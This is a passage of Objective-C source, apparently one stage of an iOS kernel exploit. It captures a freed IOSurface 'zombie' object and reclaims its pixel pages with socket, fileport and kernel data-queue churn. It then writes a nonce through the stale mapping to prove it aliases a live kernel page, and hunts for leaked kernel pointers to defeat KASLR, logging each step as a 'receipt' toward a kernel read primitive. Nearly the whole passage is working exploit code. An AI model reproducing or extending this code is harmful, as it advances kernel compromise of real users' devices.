        /* v8: CAPTURE-TIME NQ-REBIND check + NONCE SCAN. The racer may
           have caught the Z3 zombie directly (id dangles, pixel pages
           re-taken by a live kernel NQ allocation). If so, write a nonce
           through the stale surface mapping and scan the HELD batch's NQ
           maps for it — TWO userland mappings of ONE kernel page, both
           addresses logged, = the write-alias receipt. */
        {
            uint64_t c100 = 0, c800 = 0;
            p198_rq((volatile uint64_t *)((uint8_t *)fb + 0x100), &c100);
            p198_rq((volatile uint64_t *)((uint8_t *)fb + 0x800), &c800);
            int isNq = ((c100 >> 48) == 0xC980) || ((c800 >> 48) == 0xC980);
            if (isNq) {
                uint64_t which = (c100 >> 48) == 0xC980 ? c100 : c800;
                uint64_t batch = (which >> 16) & 0xffffull;
                L([NSString stringWithFormat:@"=== NQ-REBIND AT CAPTURE: marker 0x%016llx (batch %llu, seq %llu) read through "
                   @"the stale surface mapping — the freed pixel pages were re-taken by a KERNEL data-queue allocation. "
                   @"Read channel into kernel-shared memory live.", (unsigned long long)which,
                   (unsigned long long)batch, (unsigned long long)(which & 0xffffull)]);
                /* nonce scan against the held batch (r4 keeps ~300 live maps) */
                uint64_t nonce = 0x5EEDC1985EEDC198ull;
                size_t noff = ((c100 >> 48) == 0xC980) ? 0x100 : 0x800;
                volatile uint64_t *nw = (volatile uint64_t *)((uint8_t *)fb + noff);
                *nw = nonce;
                __sync_synchronize();
                int hc = atomic_load(&ns.heldCount);
                uint64_t hb = atomic_load(&ns.heldBatch);
                int found = -1;
                for (int i = 0; i < hc && i < P198_NQ_MAX; i++) {
                    uint64_t q = 0;
                    if (p198_rq((volatile uint64_t *)(uintptr_t)ns.heldMaps[i], &q) != 0) continue;
                    if (q == nonce) { found = i; break; }
                }
                if (found >= 0) {
                    L([NSString stringWithFormat:@"=== WRITE-ALIAS RECEIPT: nonce 0x%llx written through the surface mapping "
                       @"(base %p +%zu) FOUND in held NQ map %p (batch %llu, map %d) — TWO userland mappings of ONE "
                       @"kernel page. Write-through-stale-mapping into LIVE kernel-shared memory demonstrated.",
                       (unsigned long long)nonce, fb, noff, (void *)(uintptr_t)ns.heldMaps[found],
                       (unsigned long long)hb, found]);
                    [[P007Board shared] recordReceipt:@"write_alias"
                                               detail:@"stale surface mapping aliases a live kernel NQ page (nonce confirmed)"
                                              artifact:@"p198_fieldreflect_log.txt"
                                               source:@"p198"];
                } else {
                    L([NSString stringWithFormat:@"nonce not found in held batch (batch=%llu held=%llu, %d maps) — the aliased "
                       @"page's batch already rotated/freed; the marker read is still the rebind receipt, the alias "
                       @"confirmation needs a held-batch hit (re-roll or lengthen the hold).",
                       (unsigned long long)batch, (unsigned long long)hb, hc]);
                }
            }
        }
        zombie = f; zsid = sid; zbase = fb;
        p198_reflect(zombie, &cap);
        L([@"  capture-time reflection: " stringByAppendingString:p198_field_line("capture", &cap)]);
        if (p198_sfCopyVal) {
            const void *ck[3] = { CFSTR("IOSurfacePixelFormat"), CFSTR("IOSurfaceAllocSize"), CFSTR("IOSurfaceWidth") };
            for (int i = 0; i < 3; i++) {
                CFTypeRef v = p198_sfCopyVal(zombie, (CFStringRef)ck[i]);
                L([NSString stringWithFormat:@"  CopyValue(%@) at capture -> %@",
                   (__bridge NSString *)ck[i], v ? ((__bridge NSString *)v) : @"(nil)"]);
                if (v) CFRelease(v);
            }
        }
    }
    if (!zombie) {
        L(@"no zombie captured this tap — honest negative; re-tap re-rolls it.");
        L(@"hasKread=NO. Panic = receipt (pull the .ips before re-tap).");
        if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
        return log;
    }

    /* ---- S2: the reflection hunt — v4 runs ALL THREE churn classes ----
       sockets+fileports (generic zones), the r3 same-zone thread (varied-dim
       surfaces — the inner-struct refill channel), AND the r4 NQ thread
       (exact-one-16K-page kernel data queues — the PIXEL-channel kernel-page
       reclaim, the p197 lane merged in). One held object, every reclaim
       class we own competing for its freed memory simultaneously. */
    L([NSString stringWithFormat:@"--- S2: reflection hunt (sid=%u held; %d rounds; socks + surfaces + NQ kernel pages) ---",
       zsid, P198_ROUNDS]);
    struct p198_churn_shared cs;
    atomic_store(&cs.stop, false);
    cs.made = 0;
    pthread_t tch;
    pthread_attr_t ca2;
    pthread_attr_init(&ca2);
    pthread_attr_set_qos_class_np(&ca2, QOS_CLASS_USER_INITIATED, 0);
    pthread_create(&tch, &ca2, p198_r3, &cs);
    /* (the NQ thread was already started before S1 — v8) */
    int receipt = 0, refillReceipt = 0, nqReceipt = 0;
    for (int r = 0; r < P198_ROUNDS && !receipt; r++) {
        int sockOK = 0;
        for (int i = 0; i < P198_SOCKETS; i++) {
            int fd = socket(AF_INET6, SOCK_DGRAM, 0);
            if (fd < 0) continue;
            mach_port_t fp = MACH_PORT_NULL;
            if (p198_fileport) (void)p198_fileport(fd, &fp);
            if (fp != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), fp);
            close(fd);
            sockOK++;
        }
        struct p198_fields now;
        p198_reflect(zombie, &now);
        int changed = memcmp(&now, &cap, sizeof now) != 0;
        const char *which = NULL; uint64_t kv = 0;
        int kptr = p198_fields_kptr(&now, &which, &kv);
        int nz = 0, band = 0;
        uint64_t firstQ = 0; size_t firstOff = 0;
        for (size_t off = 0; off < 0x4000; off += 8) {
            uint64_t q = 0;
            if (p198_rq((volatile uint64_t *)((uint8_t *)zbase + off), &q) != 0 || !q) continue;
            nz++;
            if (!firstQ) { firstQ = q; firstOff = off; }
            if (p198_band(q)) band++;
        }
        /* v4: NQ kernel-page reclaim check — the p197 lane merged in. An NQ
           marker at +0x100/+0x800 means a kernel data-queue page re-took the
           freed pixel page: the surface mapping now aliases LIVE kernel-shared
           memory (read AND write channel). */
        uint64_t q100 = 0, q800 = 0;
        p198_rq((volatile uint64_t *)((uint8_t *)zbase + 0x100), &q100);
        p198_rq((volatile uint64_t *)((uint8_t *)zbase + 0x800), &q800);
        int nqMark = ((q100 >> 48) == 0xC980) || ((q800 >> 48) == 0xC980);
        /* v3: decode the pixel-magic identity — our captured sid's magic
           (zombie leftover) vs another surface's magic (live tenant) vs
           non-magic (foreign/kernel content). */
        NSString *pixId;
        if (!firstQ) pixId = @"all-zero";
        else if (firstQ == p198_magic(zsid)) pixId = @"OUR-captured-magic (zombie leftover)";
        else if ((firstQ >> 48) == 0xC198)
            pixId = [NSString stringWithFormat:@"other-surface magic sid=%llu",
                     (unsigned long long)(firstQ & 0xFFFFFFull)];
        else pixId = [NSString stringWithFormat:@"non-magic 0x%016llx", (unsigned long long)firstQ];
        L([NSString stringWithFormat:@"round %d: churn=%d socks +%llu surf +%llu nq (%llu batches); fields%@ pixelNZ=%d pixelBand=%d pixel[0]=%@%@",
           r, sockOK, (unsigned long long)atomic_load(&cs.made),
           (unsigned long long)atomic_load(&ns.made),
           (unsigned long long)atomic_load(&ns.batches),
           changed ? @" CHANGED" : @" same", nz, band, pixId,
           nqMark ? @"  *** NQ-MARKER PRESENT ***" : @""]);
        if (changed)
            L([p198_field_line("now", &now) stringByAppendingString:
               [NSString stringWithFormat:@"   (capture id=%u alloc=%zu w=%zu h=%zu bpr=%zu bpe=%zu)",
                cap.id, cap.alloc, cap.w, cap.h, cap.bpr, cap.bpe]]);
        if (kptr) {
            receipt = 1;
            L([NSString stringWithFormat:@"=== KPTR RECEIPT: reflected field '%s' = 0x%llx — kernel pointer through "
               @"the public getters on a freed object. KASLR-prong leak (NOT hasKread; kread32 gate).",
               which, (unsigned long long)kv]);
            if (p198_sfCopyVal) {
                CFTypeRef v = p198_sfCopyVal(zombie, CFSTR("IOSurfaceAllocSize"));
                L([NSString stringWithFormat:@"  CopyValue(AllocSize) now -> %@", v ? ((__bridge NSString *)v) : @"(nil)"]);
                if (v) CFRelease(v);
            }
        } else if (nqMark) {
            nqReceipt = 1;
            receipt = 1;
            L([NSString stringWithFormat:@"=== NQ-REBIND RECEIPT: kernel data-queue marker (0x%016llx / 0x%016llx) "
               @"read through the surface's stale userland mapping — the freed PIXEL page was re-taken by a LIVE "
               @"kernel NQ allocation. The mapping aliases kernel-shared memory: read AND write channel into "
               @"kernel-side pages demonstrated (NOT hasKread; kread32 gate).",
               (unsigned long long)q100, (unsigned long long)q800]);
        } else if (band) {
            receipt = 1;
            L([NSString stringWithFormat:@"=== PIXEL-BAND RECEIPT: kernel-band qword in the pixel mapping at +0x%03zx "
               @"(0x%016llx) — the p194-class leak channel. NOT hasKread (kread32 gate).",
               firstOff, (unsigned long long)firstQ]);
        } else if (changed) {
            refillReceipt = 1;
            L(@"=== REFILL RECEIPT: the held object's reflected fields CHANGED under same-zone surface churn — "
              @"a NEW surface object re-took the freed inner-struct slot and our stale client mapping read it. "
              @"The read-by-reuse channel is PROVEN (kread-class); a pointer-bearing refill is the kptr upgrade.");
        }
    }
    atomic_store(&cs.stop, true);
    pthread_join(tch, NULL);
    atomic_store(&ns.stop, true);
    pthread_join(tnq, NULL);   /* r4 closes its own connections */

    /* v7: POST-CHURN ID-SLOT DISCRIMINATOR — the decisive zombie test that
       does NOT depend on the freed memory being refilled. After all churn:
       if a fresh Lookup of the captured sid returns a DIFFERENT-dimensioned
       surface (an r3 varied-dim churn product took the id slot) while the
       HELD object still reflects the captured dims, the held reference is
       reading the OLD FREED inner struct through the stale client mapping —
       ZOMBIE PROVEN by id-slot lifecycle alone. */
    int zombieProven = 0;
    {
        void *f3 = p198_sfLookup(zsid);
        struct p198_fields nowF;
        p198_reflect(zombie, &nowF);
        int heldUnchanged = memcmp(&nowF, &cap, sizeof nowF) == 0;
        if (f3) {
            struct p198_fields f3f;
            p198_reflect(f3, &f3f);
            int idMoved = memcmp(&f3f, &cap, sizeof f3f) != 0;
            void *b3 = p198_sfBase(f3);
            L([NSString stringWithFormat:@"post-churn Lookup(sid=%u): id=%u alloc=%zu w=%zu h=%zu bpr=%zu bpe=%zu base=%@ (held fields%@)",
               zsid, f3f.id, f3f.alloc, f3f.w, f3f.h, f3f.bpr, f3f.bpe,
               (b3 == zbase) ? @"SAME-as-captured" : @"MOVED",
               heldUnchanged ? @" unchanged" : @" CHANGED"]);
            if (idMoved && heldUnchanged) {
                zombieProven = 1;
                L(@"=== ZOMBIE PROVEN (id-slot test): the id moved to a new tenant during churn while the "
                  @"held object still reflects the captured dims — the held reference reads the OLD FREED "
                  @"inner struct through the stale client mapping. The read-by-reuse channel is established "
                  @"at the id-slot level; the kptr upgrade needs a pointer-bearing refill.");
            }
            CFRelease(f3);
        } else {
            L([NSString stringWithFormat:@"post-churn Lookup(sid=%u) = NULL — the id went dead under the is-alive gate after churn %@", zsid,
               heldUnchanged ? @"(held fields unchanged — consistent with zombie-leftover)" : @""]);
        }
    }
    if (!receipt && !refillReceipt && !nqReceipt && !zombieProven)
        L(@"no field flip, no NQ marker, and no kernel-band content across all rounds even with all three "
          @"churn classes — the captured object was a LIVE recycle whose backing the kernel owns outright. "
          @"Honest negative; re-tap re-rolls.");

    CFRelease(zombie);
    L(@"hasKread=NO. Panic = receipt (pull the .ips before re-tap).");
    if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
    return log;
}

@end
